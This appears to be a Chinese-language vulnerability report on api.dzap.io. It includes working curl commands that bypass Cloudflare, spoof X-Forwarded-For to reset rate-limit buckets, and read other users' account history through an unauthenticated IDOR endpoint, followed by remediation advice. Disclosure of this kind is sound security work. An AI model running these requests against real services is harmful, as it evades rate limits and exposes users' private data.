# DZap：限流以客户端可控的 X-Forwarded-For 作为桶 key

## 0. 背景
- 目标：`api.dzap.io`（Cloudflare 前置，回源 Google Frontend / GFE `74.125.133.121`，证书 CN=api.dzap.io 由 Google Trust Services 签发）；同型实现 `zap.dzap.io`。
- 两条信道：经 Cloudflare 的常规入口；`curl --resolve api.dzap.io:443:74.125.133.121` 直连 GFE。
- 无需账号、无需 API key。应用层在响应头自报预算：`x-ratelimit-remaining` / `x-ratelimit-reset` / `retryAfter` / `limit` / `window`。
- `/v1/status` 侧预算 5 req/60s；`zap.dzap.io` 侧 60 req/min。

## 1. 三段互证（同一出口 IP、同一分钟内完成）

```bash
API='https://api.dzap.io'; GFE='74.125.133.121'
C=(curl -4 -sk --noproxy '*' --resolve "api.dzap.io:443:$GFE")

# ① 固定 XFF = 172.20.0.5，连打 6 次
for i in 1 2 3 4 5 6; do
  "${C[@]}" -H 'X-Forwarded-For: 172.20.0.5' -D - -o /dev/null "$API/v1/status" | grep -iE '^HTTP/2|x-ratelimit-'
done
# #1 400 remaining:4
# #2 400 remaining:3
# #3 400 remaining:2
# #4 400 remaining:1
# #5 400 remaining:0
# #6 429                     ← 桶打空

# ② 立刻换一个 XFF
"${C[@]}" -H 'X-Forwarded-For: 172.20.0.6' -D - -o /dev/null "$API/v1/status"
# → 400  remaining:4          ← 满血新桶，reset 刷新为新的时间戳

# ③ 切回旧 XFF
"${C[@]}" -H 'X-Forwarded-For: 172.20.0.5' -D - -o /dev/null "$API/v1/status"
# → 429                       ← 旧桶仍是耗尽态
```

第 ③ 步是关键：它排除了「随机抖动 / 时间窗口自然重置」的解释，坐实桶 key 真的是 header 值。

## 2. 源头确认：GFE 不剥离客户端注入的 XFF

```bash
curl -4 -sk --noproxy '*' --resolve zap.dzap.io:443:74.125.133.121 \
  -H 'X-Forwarded-For: 172.31.9.9' 'https://zap.dzap.io/v1/nonexistent-canary'
# → 404，响应体 request.headers 含：
#   "x-forwarded-for":"172.31.9.9,<真实出口IP>"
```

客户端注入值被保留在**前面**，GFE 只在尾部追加真实出口 IP。故注入值一路传到应用层限流器。

顺带确认：CF 与源站共用同一份预算（zap 侧交替走 GFE 与 CF，`remaining` 从 59→58→57→56→55→54 连续递减，`reset` 时间戳相同），
即绕 CF 本身不加配额，**XFF 才是可放大的维度**。

## 3. 判据表
| 现象 | 含义 |
|---|---|
| 同一 XFF 连打，`x-ratelimit-remaining` 单调递减到 0，第 6 发 429 | 该 header 值构成一个桶，预算 5/60s |
| 换 XFF 第 1 发 `remaining:4`、`reset` 刷新 | 换桶成功，桶 key 是 header 值 |
| 切回旧 XFF 仍 429 | 排除抖动，坐实按值分桶 |
| 任意路径（含不存在路径）都回 429 且 message 回显 path 原文 | 限流在路由匹配之前生效，429 **不是**路由存在性 oracle |

## 4. 影响面（实测放大点）
既有零鉴权 IDOR 的批量读取被 5 req/60s 卡死，而切桶后不再受限：

```bash
# 经 CF：429 retryAfter:3
# 直连 GFE 且换桶：200 / 5864B
"${C[@]}" -H 'X-Forwarded-For: 172.20.0.7' \
  "$API/v1/user/history?account=<他人地址>&chainType=evm&page=0&limit=3"
# → totalPages=368 及全量 analytics（swap/bridge/zap allTime 统计）
```

## 5. 边界与纠偏
- **只做限流绕过验证，不做 DoS**：全程 ≤1 req/s、单次连打上限 6 发、遇 429 即停换桶，不做并发压测。
- **429 不是路由存在性判据**：`{"error":"Rate limit exceeded","message":"Too many requests for route /<任意path>. ...","retryAfter":48,"limit":5,"window":60}` —— message 只是回显请求 path 原文，不存在的路径同样 429。
- **403 Route access denied 是另一层**：`/v1/best-build` 稳定返回 403 `{"error":"Route access denied",...}` 且**没有** `x-ratelimit-*` 头 ⇒ ACL 在限流中间件之前短路，与限流无关；路径归一化/编码/大小写/覆盖头/换方法/换 vhost/GFE 直连七维绕过均无效。别把 403 与限流混为一谈。
- 证伪条件：若同一 XFF 连续请求时 `remaining` 不再单调递减，或换 XFF 后仍沿用旧值，则「XFF 决定限流桶」不成立。

## 6. 修复要点（供防守方）
1) 限流桶 key 取**连接层对端地址**（或受信代理链的最右可信跳），绝不取客户端可写的 `X-Forwarded-For` 首值；
2) 若必须信任代理，配置明确的 `trusted_proxies` 白名单并从右往左取第一个不可信跳；
3) 关键读面加身份绑定（IDOR 的根因），限流只应是兜底而非唯一门槛；
4) 对 429 响应体不要回显原始 path，避免被当成探测 oracle。